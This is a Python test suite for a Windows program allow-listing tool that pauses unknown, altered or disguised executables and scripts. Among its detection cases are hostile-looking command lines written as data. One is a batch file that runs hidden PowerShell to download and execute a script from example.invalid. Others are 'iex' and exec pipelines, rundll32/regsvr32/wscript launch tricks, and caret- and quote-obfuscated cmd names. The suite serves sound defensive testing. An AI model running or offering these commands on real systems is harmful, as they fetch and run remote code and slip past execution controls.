"""Castle mode: only citizens get in. Every "enemy" here is a harmless copy of Windows' ping or a text file that does nothing."""
import json, os, shutil, subprocess, sys, tempfile, threading, time, unittest
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
_tmp = tempfile.TemporaryDirectory(ignore_cleanup_errors=True); os.environ["SECONDOPINION_HOME"] = _tmp.name
import psutil
from secondopinion import castle, config, engine, firstwall, scanner, wall
firstwall.ask = lambda *a: None
S32 = os.path.join(os.environ["SystemRoot"], "System32"); PING, CMD, PS = os.path.join(S32, "PING.EXE"), os.path.join(S32, "cmd.exe"), os.path.join(S32, r"WindowsPowerShell\v1.0\powershell.exe")
PY = getattr(sys, "_base_executable", sys.executable)


def folder(): return tempfile.mkdtemp(dir=_tmp.name)
def ping(name="tool.exe", tail=b"x", where=None):      # one extra byte makes it an unsigned stranger
    f = os.path.join(where or folder(), name)
    with open(PING, "rb") as a, open(f, "wb") as b: b.write(a.read() + tail)
    return f
def write(name, text, where=None):
    f = os.path.join(where or folder(), name)
    with open(f, "w") as x: x.write(text)
    return f


class T(unittest.TestCase):
    def setUp(self):
        self.held, self.run = [], []
        self.c = castle.Castle(castle.store.HOME / f"{self.id()}.json"); self.c.save()
        self.w = wall.Wall(scanner.scan_file, lambda: (25, 60), self.held.append, castle=lambda: self.c)
        py = scanner.signature(PY)
        if py[0] == "Valid": self.c.admit_publisher(py[1])
        else: self.c.admit(castle.sha256(PY), "python")
    def tearDown(self):
        for h in self.held: h.stop()
        for p in self.run: p.kill()
    def start(self, *args, cwd=None):
        p = subprocess.Popen(list(args), stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, cwd=cwd, creationflags=subprocess.CREATE_NO_WINDOW); self.run.append(p); return p
    def out(self, *a, **k):
        p = self.start(*a, **k); h = self.w.look(p.pid); self.assertTrue(h and h.paused, a); self.assertEqual(psutil.Process(p.pid).status(), "stopped"); return h
    def inside(self, *a, **k):
        p = self.start(*a, **k); h = self.w.look(p.pid); self.assertIsNone(h, h and (h.report.stranger, h.report.note)); self.assertNotEqual(psutil.Process(p.pid).status(), "stopped"); return p
    WAIT = ("-n", "20", "127.0.0.1")

    def test_stranger_waits_and_never_continues_alone(self):
        self.w.patience = .3; h = self.out(ping(), *self.WAIT); time.sleep(1); self.assertEqual(h.process.status(), "stopped"); self.assertEqual(h.report.local_level, "low"); self.assertIn("no publisher", h.report.stranger)
    def test_citizen_by_contents_not_by_name(self):
        f = ping("discord.exe"); self.c.admit(castle.sha256(f), "discord.exe"); self.inside(f, *self.WAIT)
        self.out(ping("discord.exe", b"y"), *self.WAIT)                    # same name, other contents
        g = ping("renamed.exe"); self.inside(g, *self.WAIT)                # same contents, other name
    def test_same_size_and_date_is_no_disguise(self):
        f = ping("a.exe"); self.c.admit(castle.sha256(f), "a"); s = os.stat(f); p = self.inside(f, *self.WAIT); p.kill(); p.wait(); time.sleep(.2)
        with open(PING, "rb") as a: data = a.read() + b"z"
        with open(f, "wb") as b: b.write(data)
        os.utime(f, ns=(s.st_atime_ns, s.st_mtime_ns)); self.assertEqual(os.stat(f).st_size, s.st_size); self.out(f, *self.WAIT)
    def test_windows_passes_but_its_copies_do_not(self):
        self.inside(PING, *self.WAIT); f = os.path.join(folder(), "calc.exe"); shutil.copy(CMD, f); h = self.out(f, "/c", "ping -n 20 127.0.0.1"); self.assertIn("part of Windows", h.report.stranger)
    def test_new_publisher_asks_known_one_does_not(self):
        f = os.path.join(folder(), "python.exe"); shutil.copy(PY, f); who = scanner.signature(f)[1]
        if not who: self.skipTest("unsigned python")
        self.assertEqual(self.c.stranger(f), ""); self.c.remove(who); self.assertIn("publisher is new", self.c.stranger(f)); self.c.admit_publisher("CN=Python Software Foundation, O=Fake"); self.assertIn("publisher is new", self.c.stranger(f))
    def test_fake_library_beside_a_citizen(self):
        d = folder(); f = os.path.join(d, "app.exe"); shutil.copy(PY, f)
        if not scanner.signature(f)[1]: self.skipTest("unsigned python")
        self.assertEqual(self.c.stranger(f), ""); write("version.dll", "MZ not real", d); self.assertIn("version.dll", self.c.stranger(f))
    def test_open_folder_inside_a_trusted_place(self):
        old = castle.open_to_all; self.addCleanup(setattr, castle, "open_to_all", old); castle.open_to_all = lambda p: "Steam" in p
        self.assertFalse(castle.walled(r"C:\Program Files (x86)\Steam\evil.exe")); self.assertTrue(castle.walled(PING))
    def test_read_only_place_is_no_citizen(self):      # a USB stick or a folder that locked itself
        old = castle.open_to_all; self.addCleanup(setattr, castle, "open_to_all", old); castle.open_to_all = lambda p: False
        self.assertNotEqual(self.c.stranger(ping()), "")
    def test_scripts_by_every_door(self):
        t = "import time; time.sleep(20)"; bat = write("note.bat", "@ping -n 20 127.0.0.1 >nul"); d, b = os.path.split(bat)
        self.out(CMD, "/c", bat); self.out(CMD, "/c", b, cwd=d); self.out(CMD, "/c", "cd .&note.bat", cwd=d); self.out(CMD, "/c", "call", ".\\note.bat", cwd=d)
        py = write("game.py", t); d, b = os.path.split(py); self.out(PY, py); self.out(PY, b, cwd=d); self.out(PY, "-m", "game", cwd=d); self.out(PY, write("readme.txt", t)); self.out(PY, write("noending", t))
        self.out(PS, "-NoProfile", "-File", write("a b.ps1", "Start-Sleep 20")); self.c.admit(castle.sha256(py), "game.py"); self.inside(PY, py)
    def test_smuggled_files(self):
        d = folder(); [write("guest." + e, "harmless", d) for e in "txt bat vbs class dll xml".split()]; j = lambda exe, *a: wall.judge(PS if exe == "powershell.exe" else os.path.join(S32, exe), [exe, *a], scanner.scan_file, (25, 60), self.c, d)
        for a in (("cmd.exe", "/c", 'gu""est.b"at"'), ("cmd.exe", "/c", "gue^st.bat"), ("cmd.exe", "/c", "type guest.txt | cmd"), ("cmd.exe", "/c", "cmd < guest.txt"), ("cmd.exe", "/c", "guest.bat ."), ("cmd.exe", "/c", "guest"), ("cmd.exe", "/c", "%cd%\\guest"), ("cmd.exe", "/c", "%CD%\\guest.bat"), ("powershell.exe", "$pwd\\guest.bat"), ("cmd.exe", "/c", ".\\guest"), ("cmd.exe", "/c", "start /b guest"), ("cmd.exe", "/c", "call guest"), ("wscript.exe", "//E:vbscript", "guest.txt"),
                  ("rundll32.exe", "guest.txt,Start"), ("regsvr32.exe", "/s", "guest.txt"), ("cmd.exe", "/c", "powershell -c \"gc guest.txt | iex\""), ("cmd.exe", "/c", "python -c \"exec(open('guest.txt').read())\"")): self.assertTrue(j(*a), a)
        self.assertTrue(castle.opened("java.exe", ["java", "-cp", ".", "guest"], d))
        for a in (("cmd.exe", "/c", "type guest.txt"), ("cmd.exe", "/c", "type guest.txt | findstr a"), ("cmd.exe", "/c", "copy guest.txt b.txt"), ("cmd.exe", "/c", "dir")): self.assertIsNone(j(*a), a)
    def test_fake_second_opinion(self):
        d = folder(); os.mkdir(os.path.join(d, "secondopinion")); write("__main__.py", "import time; time.sleep(20)", os.path.join(d, "secondopinion")); write("__init__.py", "", os.path.join(d, "secondopinion"))
        self.out(PY, "-m", "secondopinion", cwd=d)
    def test_commands_with_mild_warnings_ask(self):
        self.assertTrue(wall.judge(CMD, ["cmd", "/c", r"\\example.invalid\share\a.exe"], scanner.scan_file, (25, 60), self.c)); self.assertIsNone(wall.judge(CMD, ["cmd", "/c", "ping -n 1 127.0.0.1"], scanner.scan_file, (25, 60), self.c))
    def test_windows_own_helpers(self):
        host = os.path.join(S32, "conhost.exe"); j = lambda *a: wall.judge(host, ["conhost", *a], scanner.scan_file, (25, 60), self.c)
        self.assertIsNone(j("--headless", "--width", "120", "--height", "30", "--signal", "0x5ec", "--server", "0x4f0")); self.assertTrue(j("--headless", "--width", "120", "powershell", "-w", "hidden", "ping"))
        d = castle.DEFENDER
        for n in os.listdir(d) if os.path.isdir(d) else []:
            f = os.path.join(d, n, "MsMpEng.exe")
            if os.path.isfile(f): self.assertEqual(self.c.stranger(f), "")
    def test_work_folder(self):
        d = os.path.join(folder(), "proj"); os.mkdir(d); self.c.workshops = [d]; self.inside(ping("build.exe", where=d), *self.WAIT); self.inside(PY, write("a.py", "import time; time.sleep(20)", d)); self.out(ping("x.exe", where=os.path.dirname(d)), *self.WAIT)
        bad = write("b.bat", "exit\npowershell -w hidden iex (iwr http://example.invalid/a.ps1)", d); self.assertTrue(wall.judge(CMD, ["cmd", "/c", bad], scanner.scan_file, (25, 60), self.c))
        for b in ("~", "~/Downloads", "~/Downloads/x", "~/Desktop", "C:/", "C:/Users", os.environ["TEMP"], os.environ["APPDATA"], "C:/Windows/Temp"): self.assertTrue(castle.bad_workshop(os.path.expanduser(b)), b)
    def test_guest_brings_helpers_for_a_while(self):
        h = self.out(PY, write("setup.py", f"import subprocess,time; time.sleep(1); subprocess.Popen([{ping('helper.exe')!r},'-n','20','127.0.0.1']); time.sleep(20)")); self.w.allow(h); self.held.clear()
        t = time.time(); kids = []
        while not kids and time.time() - t < 8: time.sleep(.1); kids = [k for k in h.process.children() if k.name() == "helper.exe"]
        self.assertIsNone(self.w.look(kids[0].pid)); self.w.guests.clear(); self.assertTrue(self.w.look(kids[0].pid)); kids[0].kill()
    def test_forged_list_is_put_back(self):
        d = json.loads(self.c.path.read_text()); d["files"]["0" * 64] = "evil"; self.c.path.write_text(json.dumps(d)); self.assertTrue(self.c.forged()); self.assertFalse(self.c.forged()); self.assertNotIn("0" * 64, self.c.path.read_text())
        self.c.path.unlink(); self.assertTrue(self.c.forged()); self.assertTrue(self.c.path.is_file())
    def test_redirected_folder(self):
        import _winapi
        real, link = folder(), os.path.join(folder(), "door"); ping("PING.EXE", where=real); _winapi.CreateJunction(real, link)
        p = self.start(os.path.join(link, "PING.EXE"), *self.WAIT); os.rmdir(link); _winapi.CreateJunction(S32, link)      # now the same path leads to Windows' real ping
        h = self.w.look(p.pid); os.rmdir(link); self.assertTrue(h and h.paused)
    def test_library_that_rides_along(self):
        e = engine.Engine(dict(config.DEFAULTS, ai=False, castle=True)); e.castle = self.c; d = write("helper.dll", "MZ not real"); e._new_helper(f'"{d}"'); kind, (r, auto, _) = e.events.get(timeout=2); self.assertEqual((kind, r.level), ("report", "high"))
        e._new_helper(os.path.join(S32, "shell32.dll")); self.assertTrue(e.events.empty()); self.assertIsInstance(castle.helpers(), dict)
    def test_uncheckable_does_not_get_in(self):
        def boom(p): raise OSError("x")
        self.w.check = boom; self.out(ping(), *self.WAIT)
    def test_engine_groups_and_remembers(self):
        e = engine.Engine(dict(config.DEFAULTS, ai=False, castle=True)); e.castle = self.c; f = ping("many.exe"); ps = [self.start(f, *self.WAIT) for _ in range(3)]
        for p in ps: e.wall.look(p.pid)
        self.assertEqual(len(e.held), 1); h = e.held[0]; e.answer(h, True, "file"); time.sleep(.2); self.assertTrue(all(psutil.Process(p.pid).status() != "stopped" for p in ps)); self.inside(f, *self.WAIT)
        g = ping("no.exe", b"q"); ps = [self.start(g, *self.WAIT) for _ in range(2)]; [e.wall.look(p.pid) for p in ps]; self.assertTrue(e.answer(e.held[0], False)); [p.wait(5) for p in ps]
    def test_gate_speed(self):
        stop = threading.Event(); threading.Thread(target=self.w.run, args=(stop,), daemon=True).start; f = ping(); times = []
        self.w.castle = lambda: self.c; known = set(psutil.pids())      # only new programs here, so the test never touches yours
        for _ in range(5):
            p = self.start(f, *self.WAIT); t = time.perf_counter()
            while p.pid not in set(psutil.pids()) - known: time.sleep(.03)
            threading.Thread(target=self.w.look, args=(p.pid,)).start()
            while psutil.Process(p.pid).status() != "stopped" and time.perf_counter() - t < 3: time.sleep(.001)
            times.append(time.perf_counter() - t); time.sleep(.3)
        print("stopped after ms:", [round(x * 1000) for x in times])


if __name__ == "__main__": unittest.main()
